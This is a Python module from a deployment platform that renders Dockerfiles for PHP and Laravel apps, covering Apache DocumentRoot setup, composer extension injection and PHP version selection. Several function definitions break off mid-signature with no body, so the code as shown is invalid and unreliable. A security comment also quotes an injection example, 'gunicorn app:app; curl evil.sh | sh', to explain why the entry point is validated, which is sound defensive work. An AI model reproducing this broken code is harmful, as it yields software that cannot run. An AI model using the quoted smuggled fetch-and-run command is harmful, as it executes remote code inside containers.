"""PHP and Laravel Dockerfile rendering."""
from __future__ import annotations

import base64
import json
import logging
import os
import re
import shlex
import tarfile
from urllib.parse import urlsplit

from ..entrypoints import (
    check_package_json, check_requirements_txt, resolve_django_entrypoint,
    resolve_flask_entrypoint, resolve_fastapi_entrypoint,
    resolve_python_runtime_context, resolve_node_entrypoint,
)
from ..exceptions import DeploymentValidationError
from ..types import DeploymentConfig
from ..project_model import detect_archive_wrapper, frontend_info_from_model, strip_archive_prefix
from core.global_settings.config import MIRROR_DOCKER
from deployments.common.security import validate_celery_app, validate_shell_command

_module_logger = logging.getLogger(__name__)

from .common import _registry_config_line, _replace_cmd, _resolve_frontend_npm_registry, _strip_cmd_entrypoint

_DESTRUCTIVE_HOIST_RE = re.compile(
    r"RUN if \[ ! -f composer\.json \]; then \\\n"
    r"(?:[^\n]*\\\n)*?[^\n]*rm -rf \"\$tmp\"; \\\n"
    r"\s*fi; \\\n"
    r"\s*fi\n"
)

_PHP_EXT_PACKAGE_MAP = {
    "intl": ("libicu-dev", "intl"),
    "zip": ("libzip-dev", "zip"),
    "gd": ("libfreetype6-dev libjpeg62-turbo-dev libpng-dev", "gd"),
    "pgsql": ("libpq-dev", "pdo_pgsql"),
    "pdo_pgsql": ("libpq-dev", "pdo_pgsql"),
    "soap": ("libxml2-dev", "soap"),
    "bcmath": ("", "bcmath"),
    "mbstring": ("", "mbstring"),
    "opcache": ("", "opcache"),
    "mysqli": ("", "mysqli"),
    "pdo_mysql": ("", "pdo_mysql"),
}

def _php_member_names(tar_stream) -> list[str]:
    """Return normalized file paths from the deployment archive."""
    if tar_stream is None:
        return []
    names: list[str] = []
    try:
        import tarfile as _tf

        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            for member in tar.getmembers():
                if not member.isfile() and not member.isdir():
                    continue
                n = member.name.replace("\\", "/").lstrip("./")
                if not n or n in {".", ".."} or "/../" in f"/{n}/":
                    continue
                names.append(n)
        tar_stream.seek(0)
    except Exception:
        try:
            tar_stream.seek(0)
        except Exception:
            pass
    return names

def _detect_php_document_root(
    tar_stream,
    *,
    user_override: str | None = None,
    project_cfg=None,

def _apply_php_document_root(dockerfile: str, document_root_rel: str) -> str:
    """
    Point Apache DocumentRoot at the real application path inside the image.

    ``document_root_rel`` is relative to ``/var/www/html`` (may be empty).

    Writes a literal 000-default.conf (via base64) so Apache always serves
    the correct directory even when the zip unpacks into a single top-level
    folder. Strips older ``sed ... APACHE_DOCUMENT_ROOT`` lines that would
    nest the path (e.g. /var/www/html/App/App).
    """
    rel = (document_root_rel or "").replace("\\", "/").strip().lstrip("./").rstrip("/")
    if rel in {".", ".."} or rel.startswith("/") or "/../" in f"/{rel}/":
        rel = ""
    absolute = f"/var/www/html/{rel}" if rel else "/var/www/html"

    # 1) ENV
    if re.search(r"^ENV\s+APACHE_DOCUMENT_ROOT=", dockerfile, re.MULTILINE):
        dockerfile = re.sub(
            r"^ENV\s+APACHE_DOCUMENT_ROOT=.*$",
            f"ENV APACHE_DOCUMENT_ROOT={absolute}",
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )
    else:
        dockerfile = re.sub(
            r"(^FROM\s+[^\n]+\n)",
            rf"\1\nENV APACHE_DOCUMENT_ROOT={absolute}\n",
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )

    # 2) Remove previous auto block
    dockerfile = re.sub(
        r"\n# --- Apache DocumentRoot \(auto\) ---[\s\S]*?(?=\n(?:RUN|COPY|WORKDIR|EXPOSE|CMD|ENTRYPOINT|ENV|FROM|#)|$)",
        "\n",
        dockerfile,
        count=1,
    )

    # 3) Strip generic sed that rewrites /var/www/html -> ${ENV}
    dockerfile = re.sub(
        r"\s*&&\s*sed\s+-ri\s+-e\s+'s!/var/www/html!\$\{APACHE_DOCUMENT_ROOT\}!g'\s+/etc/apache2/sites-available/\*\.conf",
        "",
        dockerfile,
    )
    dockerfile = re.sub(
        r"\s*&&\s*sed\s+-ri\s+-e\s+'s!/var/www/!\$\{APACHE_DOCUMENT_ROOT\}!g'\s+/etc/apache2/apache2\.conf\s+/etc/apache2/conf-available/\*\.conf",
        "",
        dockerfile,
    )

    # Real newlines in the conf body (base64-encoded into the Dockerfile so
    # we never depend on printf \n expansion or shell quoting).
    conf_body = (
        "ServerName localhost\n"
        "<VirtualHost *:80>\n"
        "    ServerAdmin webmaster@localhost\n"
        "    SetEnv HTTPS on\n"
        "    SetEnv REQUEST_SCHEME https\n"
        f"    DocumentRoot {absolute}\n"
        f"    <Directory {absolute}>\n"
        "        Options FollowSymLinks\n"
        "        AllowOverride All\n"
        "        Require all granted\n"
        "        DirectoryIndex index.php index.html\n"
        "        <IfModule mod_rewrite.c>\n"
        "            RewriteEngine On\n"
        "            RewriteCond %{REQUEST_FILENAME} -f [OR]\n"
        "            RewriteCond %{REQUEST_FILENAME} -d\n"
        "            RewriteRule ^ - [END]\n"
        "        </IfModule>\n"
        "    </Directory>\n"
        "    <FilesMatch \"\\.(css|js|mjs|map|json|svg|svgz|webp|avif|png|jpe?g|gif|ico|woff2?|ttf|otf|eot)$\">\n"
        "        Require all granted\n"
        "    </FilesMatch>\n"
        "    ErrorLog ${APACHE_LOG_DIR}/error.log\n"
        "    CustomLog ${APACHE_LOG_DIR}/access.log combined\n"
        "</VirtualHost>\n"
    )
    b64 = base64.b64encode(conf_body.encode("utf-8")).decode("ascii")

    # Write the full VirtualHost via base64 — do NOT run a follow-up sed
    # that rewrites "DocumentRoot /var/www/html" because the conf we just
    # wrote already contains the correct absolute path; a prefix sed would
    # double it (e.g. /var/www/html/HASH → /var/www/html/HASH/HASH).
    apache_block = (
        "\n# --- Apache DocumentRoot (auto) ---\n"
        f"RUN echo '{b64}' | base64 -d > /etc/apache2/sites-available/000-default.conf "
        "&& sed -i 's/AllowOverride None/AllowOverride All/g' /etc/apache2/apache2.conf "
        "&& (grep -q '^ServerName ' /etc/apache2/apache2.conf || echo 'ServerName localhost' >> /etc/apache2/apache2.conf) "
        "&& a2enmod rewrite headers mime dir expires alias "
        "&& apache2ctl configtest "
        f"&& (test -d {absolute} || (echo \"WARNING: DocumentRoot {absolute} missing\" >&2))\n"
    )

    if re.search(r"^COPY\s+\.\s+/var/www/html/?\s*$", dockerfile, re.MULTILINE):
        dockerfile = re.sub(
            r"^(COPY\s+\.\s+/var/www/html/?\s*)$",
            lambda m: m.group(1) + "\n" + apache_block,
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )
    else:
        dockerfile = dockerfile.rstrip() + "\n" + apache_block

    dockerfile = re.sub(r"\n{3,}", "\n\n", dockerfile)
    # Drop orphan backslash runs left by sed-line removal
    while " \\ \\ " in dockerfile or "\\ \\ \\" in dockerfile:
        dockerfile = dockerfile.replace(" \\ \\ ", " ")
        dockerfile = dockerfile.replace("\\ \\ \\", "\\")
    return dockerfile

def _php_app_root(doc_root_rel: str) -> str:
    """
    Container path of the PHP application root (where composer.json /
    artisan live), derived from the DocumentRoot.

    ``"public"`` or ``"backend/public"`` → ``/var/www/html`` resp.
    ``/var/www/html/backend``; any other document root is used as-is.
    """
    rel = (doc_root_rel or "").replace("\\", "/").strip().strip("/")
    if not rel:
        return "/var/www/html"
    if rel == "public" or rel.endswith("/public"):
        parent = rel[: -len("/public")].rstrip("/") if rel.endswith("/public") else ""
        return f"/var/www/html/{parent}" if parent else "/var/www/html"
    return f"/var/www/html/{rel}"


# Old laravel template hoist: when composer.json was not at /var/www/html it
# deleted EVERYTHING else in the build context (including sibling frontend
# projects) and moved the composer directory up.  App-root-aware rendering
# replaced it; strip it defensively from stale templates.

def _strip_destructive_hoist(dockerfile: str) -> str:
    if "rm -rf" not in dockerfile or "composer.json" not in dockerfile:
        return dockerfile
    return _DESTRUCTIVE_HOIST_RE.sub("", dockerfile, count=1)

def _composer_info(tar_stream) -> dict:
    info = {"php_constraint": None, "extensions": []}
    try:
        import json as _json
        import tarfile as _tf
        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            candidates = [m for m in tar.getmembers() if m.isfile() and m.name.replace("\\", "/").lstrip("./").endswith("composer.json")]
            candidate = min(candidates, key=lambda m: m.name.count("/"), default=None)
            if candidate is not None:
                f = tar.extractfile(candidate)
                if f is not None:
                    data = _json.loads(f.read().decode("utf-8", "ignore"))
                    req = dict(data.get("require") or {})
                    info["php_constraint"] = str(req.get("php")) if req.get("php") else None
                    info["extensions"] = sorted({str(k)[4:].lower() for k in req if str(k).lower().startswith("ext-")})
    except Exception:
        pass
    finally:
        try:
            tar_stream.seek(0)
        except Exception:
            pass
    return info

def _php_min_version(constraint: str | None) -> str | None:
    """
    Extract the highest PHP 8.x minor mentioned in a composer constraint
    (e.g. ``^8.4``, ``>=8.4.1``, ``8.3.*`` → ``8.4`` / ``8.3``).
    """
    if not constraint:
        return None
    versions = re.findall(r"\b(8\.\d+)\b", str(constraint))
    if not versions:
        return None
    return max(versions, key=lambda v: tuple(map(int, v.split("."))))

def _resolve_php_image_version(
    *,
    constraint: str | None,
    is_laravel: bool,
    configured: str | None = None,

def _inject_php_extensions(dockerfile: str, extensions: list[str]) -> str:
    apt_packages = set()
    php_extensions = set()
    for ext in extensions:
        meta = _PHP_EXT_PACKAGE_MAP.get(ext)
        if not meta:
            continue
        pkg, php_ext = meta
        if pkg:
            apt_packages.update(pkg.split())
        php_extensions.add(php_ext)
    if not php_extensions and not apt_packages:
        return dockerfile
    blocks = ["\n# --- Composer-required PHP extensions ---"]
    if apt_packages:
        blocks.append(
            "RUN apt-get update && apt-get install -y --no-install-recommends "
            + " ".join(sorted(apt_packages))
            + " && rm -rf /var/lib/apt/lists/*"
        )
    existing = dockerfile.lower()
    install = [e for e in sorted(php_extensions) if not re.search(r"docker-php-ext-install[^\n]*\b"+re.escape(e)+r"\b", existing, re.I)]
    if install:
        blocks.append("RUN docker-php-ext-install " + " ".join(install))
    return dockerfile.rstrip() + "\n" + "\n".join(blocks) + "\n"

def _detect_php_project(tar_stream) -> dict:
    """
    Inspect the deployment archive for PHP framework / schema signals.

    Returns keys:
      is_laravel, has_composer, has_artisan, schema_files, has_vendor.
    """
    info = {
        "is_laravel": False,
        "has_composer": False,
        "has_artisan": False,
        "schema_files": [],
        "has_vendor": False,
        "composer": {"php_constraint": None, "extensions": []},
    }
    if tar_stream is None:
        return info
    try:
        import tarfile as _tf
        import json as _json

        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            names = []
            for member in tar.getmembers():
                n = member.name.replace("\\", "/").lstrip("./")
                if not n or n in {".", ".."} or "/../" in f"/{n}/":
                    continue
                names.append(n)

            for n in names:
                base = n.rsplit("/", 1)[-1]
                depth = 0 if "/" not in n else n.count("/")
                # Accept composer.json up to depth 3 (wrapper/app/composer.json)
                if base == "composer.json" and depth <= 3:
                    info["has_composer"] = True
                    try:
                        m = next(
                            (
                                x
                                for x in tar.getmembers()
                                if x.name.replace("\\", "/").lstrip("./") == n
                            ),
                            None,
                        )
                        if m is not None:
                            fobj = tar.extractfile(m)
                            if fobj is not None:
                                pkg = _json.loads(
                                    fobj.read().decode("utf-8", "ignore")
                                )
                                req = {
                                    **(pkg.get("require") or {}),
                                    **(pkg.get("require-dev") or {}),
                                }
                                if any(k.startswith("laravel/") for k in req):
                                    info["is_laravel"] = True
                                # Collect ext-* for later injection
                                info["composer"]["php_constraint"] = (
                                    str(req["php"]) if req.get("php") else None
                                )
                                info["composer"]["extensions"] = sorted(
                                    {
                                        str(k)[4:].lower()
                                        for k in req
                                        if str(k).lower().startswith("ext-")
                                    }
                                )
                    except Exception:
                        pass
                if base == "artisan" and depth <= 3:
                    info["has_artisan"] = True
                    info["is_laravel"] = True
                # Only treat as "vendor present" when autoload.php exists
                if n.endswith("vendor/autoload.php") and not n.endswith(
                    "vendor/autoload.php/"
                ):
                    info["has_vendor"] = True

            schema_candidates = (
                "schema.sql",
                "database.sql",
                "db.sql",
                "init.sql",
                "migrate.sql",
                "migrations.sql",
                "sql/schema.sql",
                "sql/init.sql",
                "database/schema.sql",
                "database/init.sql",
                "install/schema.sql",
                "install.sql",
            )
            name_set = set(names)
            for cand in schema_candidates:
                if cand in name_set:
                    info["schema_files"].append(cand)
                    continue
                for n in names:
                    if n.endswith("/" + cand) and n.count("/") <= 2:
                        info["schema_files"].append(n)
                        break

            sql_files = sorted(
                n
                for n in names
                if n.endswith(".sql")
                and n.count("/") <= 2
                and not n.startswith("vendor/")
                and "test" not in n.lower()
            )
            for n in sql_files:
                if n not in info["schema_files"] and len(info["schema_files"]) < 5:
                    info["schema_files"].append(n)

        tar_stream.seek(0)
        info["composer"] = _composer_info(tar_stream)
        tar_stream.seek(0)
    except Exception:
        try:
            tar_stream.seek(0)
        except Exception:
            pass
    return info

def _php_entrypoint_script(
    *,
    is_laravel: bool,
    schema_files: list,
    doc_root_rel: str = "",

def _inject_php_runtime(
    dockerfile: str,
    *,
    info: dict,
    doc_root_rel: str = "",
    logger=None,

def _php_app_root_from_document_root(document_root_rel: str) -> str:
    """Return the application directory for a PHP/Laravel public document root."""
    rel = (document_root_rel or "").replace("\\", "/").strip().strip("/")
    if rel in {"", "."}:
        return "/var/www/html"
    if rel == "public":
        return "/var/www/html"
    if rel.endswith("/public"):
        parent = rel[:-7].rstrip("/")
        return f"/var/www/html/{parent}" if parent else "/var/www/html"
    return f"/var/www/html/{rel}"

def _strip_base_owned_php_runtime(dockerfile: str) -> str:
    """Strip only operator-owned PHP runtime setup from the cached PHP stage."""
    canonical_packages = (
        {"git", "unzip", "libzip-dev"},
        {
            "git", "unzip", "libzip-dev", "libpng-dev",
            "libjpeg62-turbo-dev", "libfreetype6-dev",
            "libicu-dev", "libonig-dev", "libxml2-dev",
        },
        {
            "git", "unzip", "libzip-dev", "libpng-dev",
            "libjpeg62-turbo-dev", "libfreetype6-dev",
            "libicu-dev", "libonig-dev", "libxml2-dev",
            "curl", "ca-certificates",
        },
    )
    allowed_extensions = {
        "mysqli", "pdo", "pdo_mysql", "opcache", "zip", "gd",
        "intl", "bcmath", "mbstring", "exif", "pcntl",
    }

    def is_cached_php_stage_from(block: str) -> bool:
        return bool(re.match(
            r"^FROM\s+paas-base/php-apache(?:[:@]\S+)?(?:\s+AS\s+\S+)?\s*$",
            block.strip(),
            flags=re.IGNORECASE,
        ))

    def is_legacy_runtime_run(block: str) -> bool:
        normalized = " ".join(block.strip().split())
        lowered = normalized.lower()
        if "apt-get update" not in lowered:
            return False
        pkg_match = re.search(
            r"apt-get install -y --no-install-recommends (.*?) && docker-php-ext-(?:configure|install)",
            normalized,
            flags=re.IGNORECASE,
        )
        if not pkg_match:
            return False
        package_tokens = [
            token.strip("\\").strip()
            for token in pkg_match.group(1).split()
            if token.strip("\\").strip()
        ]
        packages = set(package_tokens)
        if packages not in canonical_packages:
            return False
        required = (
            "docker-php-ext-install",
            "a2enmod rewrite headers",
            "AllowOverride All",
            "opcache.enable=1",
            "/var/lib/apt/lists/*",
        )
        return all(token.lower() in lowered for token in required)

    def is_legacy_extension_run(block: str) -> bool:
        normalized = " ".join(block.strip().split())
        lowered = normalized.lower()
        if "apt-get" in lowered or "a2enmod" not in lowered:
            return False
        match = re.search(
            r"docker-php-ext-install(?:\s+-j[^\s]+)?\s+(.+?)(?:\s+&&|$)",
            normalized,
            flags=re.IGNORECASE,
        )
        if not match:
            return False
        extensions = {
            token.strip(",;").strip("\\")
            for token in match.group(1).split()
            if token.strip(",;").strip("\\")
        }
        extensions.discard("")
        return bool(extensions) and extensions.issubset(allowed_extensions) and "a2enmod rewrite headers" in lowered

    lines = dockerfile.splitlines(keepends=True)
    blocks = []
    current = []
    for line in lines:
        current.append(line)
        if not line.rstrip("\n").rstrip().endswith("\\"):
            blocks.append("".join(current))
            current = []
    if current:
        blocks.append("".join(current))

    output = []
    cached_php_stage = False
    for block in blocks:
        stripped = block.lstrip()
        if re.match(r"^FROM\s+", stripped, flags=re.IGNORECASE):
            cached_php_stage = is_cached_php_stage_from(block)
        if cached_php_stage and (is_legacy_runtime_run(block) or is_legacy_extension_run(block)):
            output.append("\n")
            continue
        output.append(block)
    return "".join(output)

def _apply_resolved_base_images(dockerfile: str, config=None) -> str:
    """Replace upstream runtime FROM stages with prebuilt operator base images.

    This pass runs after all renderer injections (including Laravel/Vite), so
    dynamically added Node stages are cached too. Unknown stages are left alone.
    """
    if config is None:
        return dockerfile
    bases = dict(getattr(config, "base_images", {}) or {})
    if not bases:
        return dockerfile

    platform = str(getattr(config, "platform", "") or "").strip().lower()
    replacements = []
    if bases.get("base_image"):
        if platform in {"php", "laravel", "lumen", "symfony", "codeigniter"}:
            replacements.append(
                (r"FROM\s+(?:[^\s/]+/)*php:[^\s]+-apache(?=\s|$)", f"FROM {bases['base_image']}")
            )
        elif platform in {"python", "django", "flask", "fastapi"}:
            replacements.append(
                (r"FROM\s+(?:[^\s/]+/)*python:[^\s]+", f"FROM {bases['base_image']}")
            )
        elif platform == "go":
            replacements.append(
                (r"FROM\s+(?:[^\s/]+/)*golang:[^\s]+", f"FROM {bases['base_image']}")
            )

    if bases.get("node_base_image"):
        replacements.append(
            (r"FROM\s+(?:[^\s/]+/)*node:[^\s]+", f"FROM {bases['node_base_image']}")
        )
    if bases.get("nginx_base_image"):
        replacements.append(
            (r"FROM\s+(?:[^\s/]+/)*nginx:[^\s/]+", f"FROM {bases['nginx_base_image']}")
        )

    out = dockerfile
    for pattern, replacement in replacements:
        out = re.sub(pattern, replacement, out, flags=re.IGNORECASE)

    # Composer is already installed in the PHP base image. Do not add a second
    # external composer stage during every application build.
    if bases.get("base_image") and (
        "php" in bases["base_image"] or "laravel" in str(getattr(config, "platform", ""))
    ):
        # The cached operator base already provides OS libraries, PHP extensions,
        # Apache modules and Composer. Do not rebuild those layers per tenant.
        out = _strip_base_owned_php_runtime(out)
        out = re.sub(
            r"^COPY\s+--from=[^\n]+/composer:2\s+/usr/bin/composer\s+/usr/bin/composer\s*$",
            "# Composer is provided by the cached PHP base image.",
            out, flags=re.MULTILINE,
        )

    return out

def _resolve_composer_mirror(config=None) -> str:
    """Resolve Composer mirror: deploy env override -> SystemSetting -> code default."""
    candidate = ""
    if config is not None:
        env = getattr(config, "environment", None) or {}
        if isinstance(env, dict):
            candidate = str(env.get("MIRROR_COMPOSER") or "").strip()
    if not candidate:
        try:
            from core import settings_service as svc
            candidate = str(svc.mirror_composer() or "").strip()
        except Exception:
            candidate = ""
    if candidate:
        return candidate
    try:
        from core.global_settings.config import MIRROR_COMPOSER
        return str(MIRROR_COMPOSER or "").strip()
    except Exception:
        return ""

def _strip_laravel_template_bootstrap(dockerfile: str) -> str:
    """
    Remove legacy Laravel template composer/bootstrap RUN blocks.

    The old template used the unresolved ``__LARAVEL_APP_ROOT__`` token and
    could fail before the canonical runtime injector ran.
    """
    dockerfile = re.sub(
        r"\n?# --- Laravel template composer install \(app-root aware\) ---\n"
        r"RUN cd __LARAVEL_APP_ROOT__\\\n"
        r"[\s\S]*?"
        r"&& test -f vendor/autoload\.php\n?",
        "\n",
        dockerfile,
        count=1,
    )
    dockerfile = re.sub(
        r"\n?RUN cd __LARAVEL_APP_ROOT__\\\n"
        r"[\s\S]*?"
        r"&& echo \"Laravel composer install OK\"\n?",
        "\n",
        dockerfile,
        count=1,
    )
    return dockerfile

def _render_php(dockerfile_template, tar_stream, config, logger):
    entry_point_override = None
    if config is not None:
        # SECURITY: validate user-supplied entry_point override before it
        # flows into supervisord command= or Dockerfile CMD.  Without this,
        # a value like "gunicorn app:app; curl evil.sh | sh" would execute
        # arbitrary shell commands inside the container at runtime.
        _raw_ep = (config.entry_point or "").strip() or None
        if _raw_ep:
            try:
                entry_point_override = validate_shell_command(_raw_ep)
            except DeploymentValidationError:
                # Re-raise with a clearer message
                raise
        else:
            entry_point_override = None

    rendered = dockerfile_template.replace("{MIRROR_DOCKER}", MIRROR_DOCKER)
    # Defensively strip the old destructive "hoist" block from stale Laravel
    # templates. When composer.json was not at the image root it used to
    # `rm -rf` everything else (including sibling frontend trees) and move
    # the composer directory up. App-root-aware rendering replaced it.
    rendered = _strip_destructive_hoist(rendered)

    user_doc_root = None
    explicit_doc_root_override = False
    project_cfg = None
    if config is not None:
        user_doc_root = getattr(config, "document_root", None)
        if user_doc_root not in (None, ""):
            explicit_doc_root_override = True
        if not user_doc_root:
            paths = getattr(config, "runtime_options", None) or {}
            if isinstance(paths, dict) and paths.get("document_root") not in (None, ""):
                user_doc_root = paths.get("document_root")
                explicit_doc_root_override = True
        env = getattr(config, "environment", None) or {}
        if not user_doc_root and isinstance(env, dict):
            user_doc_root = (
                env.get("APACHE_DOCUMENT_ROOT")
                or env.get("DOCUMENT_ROOT")
                or env.get("document_root")
            )
            if user_doc_root and str(user_doc_root).startswith("/var/www/html"):
                user_doc_root = str(user_doc_root)[len("/var/www/html") :].lstrip("/")
        try:
            from .platform_bridge import get_project_cfg

            project_cfg = get_project_cfg(config)
        except Exception:
            project_cfg = None

    # Resolve platform early so Laravel gets forced defaults even when
    # archive inspection is incomplete.
    cfg_platform = ""
    if config is not None:
        cfg_platform = (getattr(config, "platform", None) or "").lower()
    forced_laravel = cfg_platform in (
        "laravel", "lumen", "symfony", "codeigniter",
    )

    doc_root_rel = _detect_php_document_root(
        tar_stream,
        user_override=user_doc_root,
        project_cfg=project_cfg,
    )

    # Laravel ALWAYS serves from public/ after flatten.  If detection
    # returned "" but platform is laravel, force "public".
    if forced_laravel and not doc_root_rel and not explicit_doc_root_override:
        doc_root_rel = "public"
    if project_cfg is not None and not doc_root_rel:
        fw = (getattr(project_cfg, "framework", None) or "").lower()
        if fw in ("laravel", "lumen", "symfony"):
            doc_root_rel = "public"

    if logger:
        absolute = (
            f"/var/www/html/{doc_root_rel}" if doc_root_rel else "/var/www/html"
        )
        logger.info(
            "dockerfile_generation",
            f"PHP Apache DocumentRoot set to '{absolute}'.",
            progress=14,
            details={
                "document_root": absolute,
                "document_root_rel": doc_root_rel or "",
                "platform": cfg_platform or "php",
                "forced_laravel": forced_laravel,
            },
        )

    # Do NOT early-return on entry_point_override.  Previously any non-empty
    # config.entry_point (including the auto-promoted detected start_command
    # "apache2-foreground") caused an early return that skipped
    # _inject_php_runtime (composer bootstrap / migrate ENTRYPOINT) and
    # _inject_laravel_frontend_build.  Always run the full injection pipeline
    # and apply a user/detected CMD override only at the end.

    rendered = _apply_php_document_root(rendered, doc_root_rel)

    # Remove stale Laravel template blocks before injecting the canonical,
    # app-root-aware Composer bootstrap. This eliminates unresolved
    # __LARAVEL_APP_ROOT__ tokens from the generated Dockerfile.
    rendered = _strip_laravel_template_bootstrap(rendered)
    rendered = rendered.replace(
        "__LARAVEL_APP_ROOT__", _php_app_root_from_document_root(doc_root_rel)
    )

    # Detect Laravel / schema.sql and inject composer + migrate entrypoint.
    php_info = _detect_php_project(tar_stream)
    composer_meta = php_info.get("composer") or {}

    # Force Laravel flags from platform name / project_cfg BEFORE version pick
    if project_cfg is not None:
        fw = (getattr(project_cfg, "framework", None) or "").lower()
        platform_name = (getattr(project_cfg, "platform", None) or "").lower()
        if fw == "laravel" or platform_name == "laravel":
            php_info["is_laravel"] = True
            php_info["has_artisan"] = True
            php_info["has_composer"] = True
    if forced_laravel:
        php_info["is_laravel"] = True
        php_info["has_artisan"] = True

    # PHP image version: this project's composer.json requires ^8.4 /
    # laravel 13 needs >=8.3.  Default image 8.2 causes composer install
    # to fail hard — rewrite FROM php:X.Y-apache accordingly.
    configured_php = None
    if config is not None:
        configured_php = getattr(config, "php_version", None) or (
            (getattr(config, "environment", None) or {}).get("php_version")
        )
    php_tag = _resolve_php_image_version(
        constraint=composer_meta.get("php_constraint"),
        is_laravel=bool(php_info.get("is_laravel") or forced_laravel),
        configured=str(configured_php) if configured_php else None,
    )
    rendered = re.sub(
        r"(php:)[^\s/]+(-apache)",
        lambda m: f"{m.group(1)}{php_tag}{m.group(2)}",
        rendered,
        count=1,
        flags=re.IGNORECASE,
    )
    if logger:
        logger.info(
            "dockerfile_generation",
            f"PHP image version set to {php_tag}.",
            progress=14,
            details={
                "php_version": php_tag,
                "constraint": composer_meta.get("php_constraint"),
                "is_laravel": bool(php_info.get("is_laravel") or forced_laravel),
            },
        )
        # Keep Composer detection authoritative. A plain PHP project without
        # composer.json must remain a plain PHP/Apache application even when
        # deployment logging is enabled.
        #
        # We intentionally do not force has_composer here: that previously
        # turned a package containing only index.html into a Composer project
        # and caused the generated Dockerfile to fail at the composer guard.
        if not php_info.get("has_vendor"):
            php_info["has_vendor"] = False
        extra = getattr(project_cfg, "extra", None) or {}
        if isinstance(extra, dict) and extra.get("writable_dirs"):
            php_info["writable_dirs"] = list(extra["writable_dirs"])
        else:
            php_info.setdefault("writable_dirs", [])
            for d in ("storage", "bootstrap/cache"):
                if d not in php_info["writable_dirs"]:
                    php_info["writable_dirs"].append(d)

    rendered = _inject_php_runtime(
        rendered,
        info=php_info,
        doc_root_rel=doc_root_rel or "",
        logger=logger,
    )

    if php_info.get("is_laravel") or forced_laravel:
        rendered = _inject_laravel_frontend_build(
            rendered,
            tar_stream=tar_stream,
            config=config,
            logger=logger,
        )

    # Apply user/detected entry_point only after all injections so that
    # composer bootstrap and Laravel frontend build are never skipped.
    if entry_point_override:
        rendered = _replace_cmd(rendered, entry_point_override)
    return rendered

def _detect_laravel_frontend(
    tar_stream, *, logger=None, progress: int | None = None, project_model=None,

def _inject_laravel_frontend_build(
    dockerfile: str,
    *,
    tar_stream,
    config=None,
    logger=None,
